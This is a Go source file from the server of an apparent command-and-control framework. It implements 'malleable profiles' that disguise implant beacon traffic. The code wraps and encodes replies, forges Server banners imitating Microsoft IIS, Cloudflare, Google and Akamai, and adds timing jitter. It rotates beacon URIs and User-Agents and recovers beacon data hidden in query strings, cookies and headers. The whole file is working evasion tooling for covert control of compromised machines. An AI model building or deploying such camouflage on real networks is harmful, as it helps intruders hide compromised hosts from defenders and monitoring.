package server

import (
	"bytes"
	"encoding/json"
	"fmt"
	"log/slog"
	"math/rand"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/r0si/zshell/internal/db"
	"github.com/r0si/zshell/internal/malleable"
)

func (s *Server) applyMalleableProfile(c *gin.Context, body []byte, listenerProfile string) {
	s.configMu.RLock()
	mp := s.cfg.Malleable
	s.configMu.RUnlock()
	if !mp.Enabled {
		c.Data(http.StatusOK, "application/json", body)
		return
	}

	// Explicit operator headers first: they win over every decoy and every
	// profile branch below (previously a preset silently dropped them).
	for k, v := range mp.Headers {
		c.Header(k, v)
	}
	// Per-beacon response decoys fill the gaps the operator left open.
	profileName := s.effectiveProfileName(listenerProfile)
	s.applyDecoyHeaders(c, profileName)

	// Apply named profile preset if set
	if profileName != "" {
		presets := malleable.PredefinedProfiles()
		if profile, ok := presets[profileName]; ok {
			s.applyProfilePreset(c, body, profile)
			return
		}
		// v2 file-based profile (data/profiles/<name>.json): apply its
		// ServerOutput chain + headers so custom chains actually encode.
		if out, ct, headers, ok := s.applyV2FileProfile(profileName, body); ok {
			for k, v := range headers {
				setHeaderUnlessExplicit(c, k, v)
			}
			setHeaderUnlessExplicit(c, "Content-Type", ct)
			c.Status(http.StatusOK)
			c.Writer.Write(out)
			return
		}
	}

	statusCode := mp.StatusCode
	if statusCode < 100 || statusCode > 599 {
		statusCode = http.StatusOK
	}

	// Agent-symmetric cover pair (never v2/preset bytes directly: the agent
	// strips exactly the pair it learned, anything else bricks parsing).
	wrapped := string(body)
	prepend, appendStr := s.effectiveCoverTokens(profileName)
	if prepend != "" {
		wrapped = prepend + wrapped
	}
	if appendStr != "" {
		wrapped = wrapped + appendStr
	}

	// Explicit headers were already written up front (shared by all branches).
	ct := mp.ContentType
	if ct == "" {
		ct = "application/json"
	}
	setHeaderUnlessExplicit(c, "Content-Type", ct)

	c.Status(statusCode)
	c.Writer.WriteString(wrapped)
}

// setHeaderUnlessExplicit writes a profile/preset/default header only when the
// operator did not already set that header explicitly (mp.Headers is applied
// first and always wins). Presence is checked on the header map: an explicit
// empty value is still an explicit choice.
func setHeaderUnlessExplicit(c *gin.Context, name, value string) {
	if _, exists := c.Writer.Header()[http.CanonicalHeaderKey(name)]; exists {
		return
	}
	c.Header(name, value)
}

// filterPoolURI keeps a rotation URI only if it stays path-only on the
// already-connected C2 host. Defense in depth: profile validation rejects
// these first, but rotation must never steer beacons at absolute URLs even
// if validation ever relaxes.
func filterPoolURI(u string) (string, bool) {
	u = strings.TrimSpace(u)
	if u == "" || !strings.HasPrefix(u, "/") || strings.ContainsAny(u, " \t\r\n") {
		return "", false
	}
	return u, true
}

// filterPoolUA drops blank or header-injecting User-Agent pool entries.
func filterPoolUA(ua string) (string, bool) {
	ua = strings.TrimSpace(ua)
	if ua == "" || strings.ContainsAny(ua, "\r\n") {
		return "", false
	}
	return ua, true
}

// profileBeaconPools returns the per-beacon rotation pools from the active
// profile: request URIs and User-Agent strings. Empty pools disable that
// rotation axis (agent keeps its fixed value). Entries are sanitized so a
// hostile profile file cannot steer beacons at exfiltration targets — URIs
// stay path-only on the already-connected C2 host.
func (s *Server) profileBeaconPools(listenerProfile string) (uris []string, userAgents []string) {
	profileName := s.effectiveProfileName(listenerProfile)
	if profileName == "" {
		return nil, nil
	}
	seenURI := make(map[string]bool)
	addURI := func(u string) {
		u, ok := filterPoolURI(u)
		if !ok {
			return
		}
		if !seenURI[u] {
			seenURI[u] = true
			uris = append(uris, u)
		}
	}
	seenUA := make(map[string]bool)
	addUA := func(ua string) {
		ua, ok := filterPoolUA(ua)
		if !ok {
			return
		}
		if !seenUA[ua] {
			seenUA[ua] = true
			userAgents = append(userAgents, ua)
		}
	}
	if profile, ok := malleable.PredefinedProfiles()[profileName]; ok {
		for _, u := range profile.HTTPPost.URI {
			addURI(u)
		}
		for _, u := range profile.HTTPGet.URI {
			addURI(u)
		}
		addUA(profile.HTTPPost.Headers["User-Agent"])
		addUA(profile.HTTPGet.Headers["User-Agent"])
		return uris, userAgents
	}
	if v2 := s.loadV2Profile(profileName); v2 != nil {
		for _, u := range v2.BeaconURIs {
			addURI(u)
		}
		for _, u := range v2.URIs {
			addURI(u)
		}
		if v2.BeaconURI != "" {
			addURI(v2.BeaconURI)
		}
		for _, ua := range v2.UserAgents {
			addUA(ua)
		}
		if v2.UserAgent != "" {
			addUA(v2.UserAgent)
		}
	}
	return uris, userAgents
}

// profileJitterPools returns the per-beacon jitter pools from the active
// profile: junk-query parameter names and decoy "Name: value" headers.
// Sources: preset JitterCfg.ParameterNames, v2 parameter_names /
// request_header_pool. Empty pools disable that axis.
func (s *Server) profileJitterPools(listenerProfile string) (params []string, headers []string) {
	profileName := s.effectiveProfileName(listenerProfile)
	if profileName == "" {
		return nil, nil
	}
	seenParam := make(map[string]bool)
	addParam := func(p string) {
		p = strings.TrimSpace(p)
		if p == "" || strings.ContainsAny(p, " \t\r\n=&;") {
			return
		}
		if !seenParam[p] {
			seenParam[p] = true
			params = append(params, p)
		}
	}
	seenHeader := make(map[string]bool)
	addHeader := func(line string) {
		name, value, ok := splitPoolHeader(line)
		if !ok || !fieldSafePoolValue(value) {
			return
		}
		// Functional headers never rotate (framing/auth/routing); the agent
		// enforces the same skip list, this keeps the delivered pool clean.
		switch strings.ToLower(name) {
		case "content-type", "content-length", "host", "cookie", "user-agent",
			"authorization", "proxy-authorization":
			return
		}
		if !seenHeader[line] {
			seenHeader[line] = true
			headers = append(headers, name+": "+value)
		}
	}
	if profile, ok := malleable.PredefinedProfiles()[profileName]; ok {
		for _, p := range profile.Jitter.ParameterNames {
			addParam(p)
		}
		return params, headers
	}
	if v2 := s.loadV2Profile(profileName); v2 != nil {
		for _, p := range v2.ParameterNames {
			addParam(p)
		}
		for _, h := range v2.RequestHeaderPool {
			addHeader(h)
		}
	}
	return params, headers
}

// splitPoolHeader splits a "Name: value" pool line. Shared with the agent
// parser convention (same wire, newline-joined).
func splitPoolHeader(line string) (name, value string, ok bool) {
	i := strings.Index(line, ":")
	if i < 0 {
		return "", "", false
	}
	name, value = strings.TrimSpace(line[:i]), strings.TrimSpace(line[i+1:])
	if name == "" || value == "" {
		return "", "", false
	}
	return name, value, true
}

// fieldSafePoolValue mirrors the agent-safe value check: no CTLs that could
// split headers on the wire (validation already rejects these at load).
func fieldSafePoolValue(v string) bool {
	return !strings.ContainsAny(v, "\r\n")
}

// decoyServerPools maps profile families to plausible Server banners. A
// microsoft profile answering as nginx is worse camouflage than none.
var decoyServerPools = map[string][]string{
	"microsoft":  {"Microsoft-IIS/10.0", "Microsoft-IIS/8.5", "Microsoft-HTTPAPI/2.0"},
	"cloudflare": {"cloudflare"},
	"google":     {"gws", "Google-Analytics"},
	"akamai":     {"AkamaiGHost"},
	"":           {"nginx/1.24.0", "Apache/2.4.58", "Microsoft-IIS/10.0", "cloudflare"},
}

var decoyCacheControls = []string{"no-store", "private, max-age=0"}

// applyDecoyHeaders sets per-beacon randomized response headers: a family
// Server banner, an X-Request-Id, a Cache-Control variant and the headers a
// normal JSON endpoint carries (nosniff, Vary). Keys already present on the
// wire (explicit operator headers, written first) are left untouched. A bare
// malleable-enabled listener answers with the neutral pool: sending no Server
// banner at all is itself a fingerprint.
func (s *Server) applyDecoyHeaders(c *gin.Context, profileName string) {
	has := func(name string) bool {
		_, exists := c.Writer.Header()[http.CanonicalHeaderKey(name)]
		return exists
	}
	lower := strings.ToLower(profileName)
	pool := decoyServerPools[""]
	for family, candidates := range decoyServerPools {
		if family != "" && strings.Contains(lower, family) {
			pool = candidates
			break
		}
	}
	// #nosec G404 -- decoy headers and reply jitter: unpredictability here is cosmetic, not key material.
	if !has("Server") {
		c.Header("Server", pool[rand.Intn(len(pool))]) // #nosec G404
	}
	if !has("X-Request-Id") {
		// #nosec G404 -- a tracing id, never a security token.
		c.Header("X-Request-Id", fmt.Sprintf("%016x", rand.Uint64())) // #nosec G404
	}
	if !has("Cache-Control") {
		c.Header("Cache-Control", decoyCacheControls[rand.Intn(len(decoyCacheControls))]) // #nosec G404
	}
	if !has("X-Content-Type-Options") {
		c.Header("X-Content-Type-Options", "nosniff")
	}
	if !has("Vary") {
		c.Header("Vary", "Accept-Encoding")
	}
}

// beaconJitterSleep sleeps between attempts. Overridden in tests to avoid
// real-time waits.
var beaconJitterSleep = time.Sleep

// jitterBeaconResponse decorrelates reply timing with a random 0..N ms delay
// (N = malleable.resp_jitter_ms, 0 disables). Identical envelopes then differ
// in arrival timing beacon to beacon. Cheap: one timer per reply.
func (s *Server) jitterBeaconResponse() {
	maxMs := 0
	if s != nil && s.cfg != nil {
		s.configMu.RLock()
		maxMs = s.cfg.Malleable.RespJitterMs
		s.configMu.RUnlock()
	}
	if maxMs <= 0 {
		return
	}
	// #nosec G404 -- reply-timing jitter only.
	beaconJitterSleep(time.Duration(rand.Intn(maxMs+1)) * time.Millisecond) // #nosec G404
}

// sanitizeProfileName strips a profile name to filesystem-safe characters
// (shared by every data/profiles/<name>.json lookup).
func sanitizeProfileName(name string) string {
	return strings.Map(func(r rune) rune {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '_' || r == '-' {
			return r
		}
		return '_'
	}, strings.TrimSpace(name))
}

// loadV2Profile reads and migrates a v2/v1 profile file by name. Nil on any
// failure (missing file, bad JSON, bad chain) — callers treat nil as
// "no file profile" and fall back to presets or bare config.
func (s *Server) loadV2Profile(name string) *malleable.ProfileV2 {
	sanitized := sanitizeProfileName(name)
	if sanitized == "" {
		return nil
	}
	raw, err := os.ReadFile(filepath.Join(s.profileDataDir(), "profiles", sanitized+".json"))
	if err != nil {
		// Missing file is the normal case for preset names: silent.
		return nil
	}
	v2, err := malleable.MigrateProfileJSON(raw, sanitized)
	if err != nil || v2 == nil {
		// Present-but-broken file: every beacon would hit this, so count
		// every failure but warn throttled — otherwise a bad deploy either
		// floods the log or fails silently fleet-wide.
		s.noteMalleableEvent("profile_load_fail", sanitized)
		return nil
	}
	return v2
}

// malleableWarnThrottle bounds failure warnings: a broken profile fails on
// every beacon, so unthrottled warns would flood the log.
var (
	malleableWarnMu sync.Mutex
	malleableWarnAt = map[string]time.Time{}
)

// noteMalleableEvent counts a malleable failure for observability and warns
// throttled (5 min per outcome+profile) so broken profiles are visible
// without log-flooding the beacon hot path.
func (s *Server) noteMalleableEvent(outcome, profile string) {
	if s.metrics != nil && s.metrics.MalleableEventsTotal != nil {
		s.metrics.MalleableEventsTotal.WithLabelValues(outcome, profile).Inc()
	}
	key := outcome + "\x00" + profile
	now := time.Now()
	malleableWarnMu.Lock()
	last, ok := malleableWarnAt[key]
	if !ok || now.Sub(last) >= 5*time.Minute {
		malleableWarnAt[key] = now
		ok = false
	}
	malleableWarnMu.Unlock()
	if !ok {
		slog.Warn("Malleable profile failure", "outcome", outcome, "profile", profile)
	}
}

// effectiveCoverTokens returns the prepend/append pair the server wraps
// around beacon bodies AND the agent strips on read. Single source for all
// four sites (HTTP wrap, raw wrap, registration push, build bake): the pair
// is atomic because the agent strips exactly one pair — mixing mp.Prepend
// with a v2 file's Append (or vice versa) bricks live agents.
//
// Precedence: explicit mp.Prepend/mp.Append win as a pair whenever either is
// set; otherwise the active v2 file's pair; named presets define no raw
// bytes (cover via transform chains the agent decodes on HTTP) so they
// resolve empty — raw transports under a preset stay bare by construction.
func (s *Server) effectiveCoverTokens(listenerProfile string) (prepend, appendStr string) {
	s.configMu.RLock()
	mpPre, mpApp := s.cfg.Malleable.Prepend, s.cfg.Malleable.Append
	s.configMu.RUnlock()
	if mpPre != "" || mpApp != "" {
		return mpPre, mpApp
	}
	if v2 := s.loadV2Profile(s.effectiveProfileName(listenerProfile)); v2 != nil {
		return v2.Prepend, v2.Append
	}
	return "", ""
}

// profileDataDir resolves the profiles directory without panicking on a
// partially-constructed Server (tests). It replaces the silent recover()
// guards previously wrapped around implantDataDir().
func (s *Server) profileDataDir() string {
	if s != nil && s.cfg != nil {
		if d := s.implantDataDir(); d != "" {
			return d
		}
	}
	return "data"
}

// stripMalleableRequest removes the request-side malleable prepend/append that
// the agent wraps around its OUTGOING beacon body (see wrapMalleableRequest on
// the agent). Mirrors stripMalleableWrapping but uses the request-side tokens
// from the server's malleable config. The operation is the inverse of the
// agent's wrap, so the enclosed JSON envelope is recovered unchanged. When no
// request-side transform is configured the body is returned untouched.
func (s *Server) stripMalleableRequest(raw []byte, listenerProfile string) []byte {
	prepend, appendStr := s.effectiveRequestTokens(listenerProfile)

	switch {
	case prepend == "" && appendStr == "":
		return raw
	case prepend == "":
		return bytes.TrimSuffix(raw, []byte(appendStr))
	case appendStr == "":
		return bytes.TrimPrefix(raw, []byte(prepend))
	default:
		raw = bytes.TrimPrefix(raw, []byte(prepend))
		return bytes.TrimSuffix(raw, []byte(appendStr))
	}
}

// effectiveRequestTokens resolves the request-side wrap pair the agent puts on
// its outgoing beacons and the server strips on inbound. A profile file's own
// pair wins over the server-wide one when it defines either half, mirroring
// how the agent was built for that listener.
func (s *Server) effectiveRequestTokens(listenerProfile string) (prepend, appendStr string) {
	s.configMu.RLock()
	prepend = s.cfg.Malleable.RequestPrepend
	appendStr = s.cfg.Malleable.RequestAppend
	s.configMu.RUnlock()
	if v2 := s.loadV2Profile(s.effectiveProfileName(listenerProfile)); v2 != nil {
		if v2.RequestPrepend != "" || v2.RequestAppend != "" {
			prepend, appendStr = v2.RequestPrepend, v2.RequestAppend
		}
	}
	return prepend, appendStr
}

// effectiveRequestHeaders resolves the request headers the agent puts on its
// outgoing beacons. The global inline map wins when the operator set one;
// otherwise the active v2 profile's request_headers apply — the same
// precedence the build-time NormalizeImplantConfig uses, so a live snapshot
// never clears headers that were compiled into the agent from its profile.
func (s *Server) effectiveRequestHeaders(listenerProfile string) map[string]string {
	s.configMu.RLock()
	configured := s.cfg.Malleable.RequestHeaders
	s.configMu.RUnlock()
	if len(configured) > 0 {
		return configured
	}
	if v2 := s.loadV2Profile(s.effectiveProfileName(listenerProfile)); v2 != nil && len(v2.RequestHeaders) > 0 {
		return v2.RequestHeaders
	}
	return nil
}

// effectiveRespDecodeWire returns the agent-side response decode chain in
// force for a listener, or "" when the server is not shaping replies. It is
// deliberately gated on malleable.enabled: with shaping disabled the HTTP
// responder sends a plain JSON body (applyMalleableProfile early-returns), so
// shipping a preset/file ServerOutput chain would make the agent run a reverse
// pipeline over data that was never encoded and every beacon reply would fail
// to decode. A missing or unknown profile also yields "" (a preset with no
// output chain is a pass-through anyway).
func (s *Server) effectiveRespDecodeWire(listenerProfile string) string {
	s.configMu.RLock()
	enabled := s.cfg != nil && s.cfg.Malleable.Enabled
	s.configMu.RUnlock()
	if !enabled {
		return ""
	}
	profileName := s.effectiveProfileName(listenerProfile)
	if profileName == "" {
		// With no named profile the HTTP responder only uses the generic
		// wrap/status path, which never applies an output transform chain.
		return ""
	}
	if profile, ok := malleable.PredefinedProfiles()[profileName]; ok {
		if profile == nil {
			return ""
		}
		return profile.HTTPPostOutputString()
	}
	// The responder takes its v2-file branch for every loadable non-default
	// profile (regardless of content type/status): applyV2FileProfile declines
	// only for a missing file or the "default" sentinel.
	if sanitizeProfileName(profileName) == "default" || s.loadV2Profile(profileName) == nil {
		return ""
	}
	return s.v2RespDecodeWire(profileName)
}

// effectivePlacementsJSON returns the placement list in force for a listener as
// JSON (the same resolution order as the request path: global inline config
// first, else the active profile file), or "" when none is configured. It
// feeds the runtime network config so profile edits take effect on live agents.
func (s *Server) effectivePlacementsJSON(listenerProfile string) string {
	pls := s.activePlacementSet(listenerProfile)
	if len(pls) == 0 {
		return ""
	}
	out, err := json.Marshal(pls)
	if err != nil {
		return ""
	}
	return string(out)
}

// activePlacements returns the server-side placement list: global config
// Placements JSON first, else the active profile file's placements.
func (s *Server) activePlacements(listenerProfile string) []malleable.PlacementV2 {
	return s.activePlacementSet(listenerProfile)
}

// extractPlacedBody tries each configured placement location and returns the
// decoded envelope bytes when one yields a plausible beacon frame. It returns
// nil when no placement is configured or none decodes, in which case the
// caller falls back to the request body. Cover-copy model: the placed value
// decodes (chain reverse) to the padded+wrapped body, so strip+unpad apply
// before the cheap '{' plausibility check — no decrypt attempted here.
func (s *Server) extractPlacedBody(c *gin.Context, listenerProfile string) []byte {
	pls := s.activePlacements(listenerProfile)
	if len(pls) == 0 {
		return nil
	}
	tryDecode := func(encoded string, chain string) []byte {
		if strings.TrimSpace(encoded) == "" {
			return nil
		}
		var steps []malleable.Transform
		for _, st := range malleable.ParseWireCached(chain) {
			steps = append(steps, malleable.Transform{Type: st.Type, Value: st.Value})
		}
		decoded := []byte(encoded)
		if len(steps) > 0 {
			tb := &malleable.TransformBlock{Transforms: steps}
			out, err := tb.Apply(decoded, false)
			if err != nil {
				return nil
			}
			decoded = out
		}
		decoded = s.stripMalleableRequest(decoded, listenerProfile)
		decoded = s.stripBodyPadding(decoded)
		trimmed := bytes.TrimSpace(decoded)
		if len(trimmed) > 0 && trimmed[0] == '{' {
			return decoded
		}
		return nil
	}
	// The scan is by value, because the parameter name may rotate per beacon through the
	// profile's pool - but it is BOUNDED: this endpoint is unauthenticated, and an
	// unbounded scan let one request carrying thousands of parameters buy thousands of
	// decode passes before any beacon work happened. A real beacon sends one value.
	budget := maxPlacementDecodeBudget
	candidates := 0
	for _, pl := range pls {
		kind, name, ok := malleable.ParsePlacementTarget(pl.Target)
		if !ok {
			continue
		}
		switch kind {
		case "query":
			// Refuse to parse a pathological query string at all: url.ParseQuery allocates
			// for every parameter, and that cost lands BEFORE the per-value budget below.
			// A real beacon sends a short query; 64 KiB is far above it and far below what
			// makes the parse itself worth attacking.
			if len(c.Request.URL.RawQuery) > maxPlacementQueryBytes {
				break
			}
			for _, vals := range c.Request.URL.Query() {
				for _, v := range vals {
					if candidates >= maxPlacementCandidates || budget <= 0 {
						return nil
					}
					candidates++
					budget -= len(v)
					if len(v) > maxPlacementValueBytes {
						continue
					}
					if dec := tryDecode(v, pl.Chain); dec != nil {
						return dec
					}
				}
			}
			_ = name
		case "cookie":
			// Same bounded scan-all policy as query for rotated names.
			for _, ck := range c.Request.Cookies() {
				if candidates >= maxPlacementCandidates || budget <= 0 {
					return nil
				}
				candidates++
				budget -= len(ck.Value)
				if len(ck.Value) > maxPlacementValueBytes {
					continue
				}
				if dec := tryDecode(ck.Value, pl.Chain); dec != nil {
					return dec
				}
			}
		case "header":
			if dec := tryDecode(c.GetHeader(name), pl.Chain); dec != nil {
				return dec
			}
		default:
			continue
		}
	}
	return nil
}

// applyMalleableWrapping wraps a raw (non-HTTP) beacon response body with the
// configured malleable prepend/append bytes so raw TCP/SMB links get the same
// cover as the HTTP transport. Headers/status are intentionally omitted because
// a raw socket has no HTTP semantics; the agent strips the identical bytes on
// read via stripMalleableWrapping. The operation is a no-op when malleable is
// disabled or no prepend/append is configured, preserving backward-compatible
// framing for links that do not use a profile.
func (s *Server) applyMalleableWrapping(body []byte, listenerProfile string) []byte {
	s.configMu.RLock()
	enabled := s.cfg.Malleable.Enabled
	s.configMu.RUnlock()
	if !enabled {
		return body
	}
	// Agent-symmetric pair: raw agents strip exactly these bytes. Never v2 or
	// preset bytes directly — the agent never learns those strip tokens.
	prepend, appendStr := s.effectiveCoverTokens(listenerProfile)
	wrapped := string(body)
	if prepend != "" {
		wrapped = prepend + wrapped
	}
	if appendStr != "" {
		wrapped = wrapped + appendStr
	}
	return []byte(wrapped)
}

// applyV2FileProfile loads a v2/v1 profile file by name and applies its
// ServerOutput chain. Returns (body, contentType, headers, ok).
func (s *Server) applyV2FileProfile(name string, body []byte) ([]byte, string, map[string]string, bool) {
	v2 := s.loadV2Profile(name)
	if v2 == nil || sanitizeProfileName(name) == "default" {
		return nil, "", nil, false
	}
	out := body
	if len(v2.ServerOutput) > 0 {
		tb := &malleable.TransformBlock{}
		for _, st := range v2.ServerOutput {
			tb.Transforms = append(tb.Transforms, malleable.Transform{Type: st.Type, Value: st.Value})
		}
		if enc, err := tb.Apply(body, true); err == nil {
			out = enc
		} else {
			// The agent cannot decode what was never encoded: count it and
			// fall back to the symmetric cover pair instead of a raw body.
			s.noteMalleableEvent("encode_fail", sanitizeProfileName(name))
			prepend, appendStr := s.effectiveCoverTokens(name)
			if prepend != "" {
				out = append([]byte(prepend), out...)
			}
			if appendStr != "" {
				out = append(out, []byte(appendStr)...)
			}
		}
	} else {
		// Agent-symmetric pair, never v2.Prepend/Append raw: the agent strips
		// exactly effectiveCoverTokens (see its doc). A v2 file whose own
		// pair differs only takes effect when mp.* are both empty — then the
		// helper returns the v2 pair and everything stays symmetric.
		prepend, appendStr := s.effectiveCoverTokens(name)
		if prepend != "" {
			out = append([]byte(prepend), out...)
		}
		if appendStr != "" {
			out = append(out, []byte(appendStr)...)
		}
	}
	headers := map[string]string{}
	for k, v := range v2.Headers {
		headers[k] = v
	}
	ct := headers["Content-Type"]
	if ct == "" {
		ct = "text/plain"
	}
	return out, ct, headers, true
}

// v2RespDecodeWire returns the agent wire form of a file profile's ServerOutput.
func (s *Server) v2RespDecodeWire(name string) string {
	v2 := s.loadV2Profile(name)
	if v2 == nil {
		return ""
	}
	return malleable.StepsToWire(v2.ServerOutput)
}

func (s *Server) applyProfilePreset(c *gin.Context, body []byte, profile *malleable.Profile) {
	// Apply output transforms
	if profile.HTTPPost.Output != nil {
		transformed, err := profile.HTTPPost.Output.Apply(body, true)
		if err == nil {
			body = transformed
		} else {
			s.noteMalleableEvent("encode_fail", profile.Name)
			prepend, appendStr := s.effectiveCoverTokens("")
			if prepend != "" {
				body = append([]byte(prepend), body...)
			}
			if appendStr != "" {
				body = append(body, []byte(appendStr)...)
			}
		}
	}

	wrapped := string(body)

	for k, v := range profile.HTTPPost.Headers {
		setHeaderUnlessExplicit(c, k, v)
	}

	ct := profile.HTTPPost.Headers["Content-Type"]
	if ct == "" {
		ct = "text/plain"
	}
	setHeaderUnlessExplicit(c, "Content-Type", ct)

	c.Status(http.StatusOK)
	c.Writer.WriteString(wrapped)
}

// effectiveProfileName resolves the profile actually in force for a request:
// the listener's own malleable_profile when set, otherwise the server-wide
// malleable.profile_name. Names are sanitized here so a DB value can never
// escape the profiles directory.
func (s *Server) effectiveProfileName(listenerProfile string) string {
	if name := sanitizeProfileName(listenerProfile); name != "" {
		return name
	}
	if s == nil || s.cfg == nil {
		return ""
	}
	s.configMu.RLock()
	name := s.cfg.Malleable.ProfileName
	s.configMu.RUnlock()
	return name
}

// listenerProfileName returns the DB-configured profile for a listener id.
// Empty when the listener inherits the server-wide profile or the row is gone.
func (s *Server) listenerProfileName(listenerID uint) string {
	if s == nil || s.db == nil || listenerID == 0 {
		return ""
	}
	var name string
	if err := s.db.Model(&db.Listener{}).Where("id = ?", listenerID).Pluck("malleable_profile", &name).Error; err != nil {
		return ""
	}
	return strings.TrimSpace(name)
}

// requestListenerProfile resolves the profile for an inbound HTTP beacon from
// the X-Listener-Id header. An unauthenticated request cannot be trusted to
// name a listener for authorisation, but the profile only shapes wire cover:
// the wrong pick makes the body undecodable, not privileged, and the envelope
// still authenticates itself. Absent/unknown ids fall back to the server-wide
// profile.
func (s *Server) requestListenerProfile(c *gin.Context) string {
	if c == nil {
		return ""
	}
	if raw := c.GetHeader("X-Listener-Id"); raw != "" {
		if id, err := strconv.ParseUint(raw, 10, 64); err == nil {
			if name := s.listenerProfileName(uint(id)); name != "" {
				return name
			}
		}
	}
	return ""
}
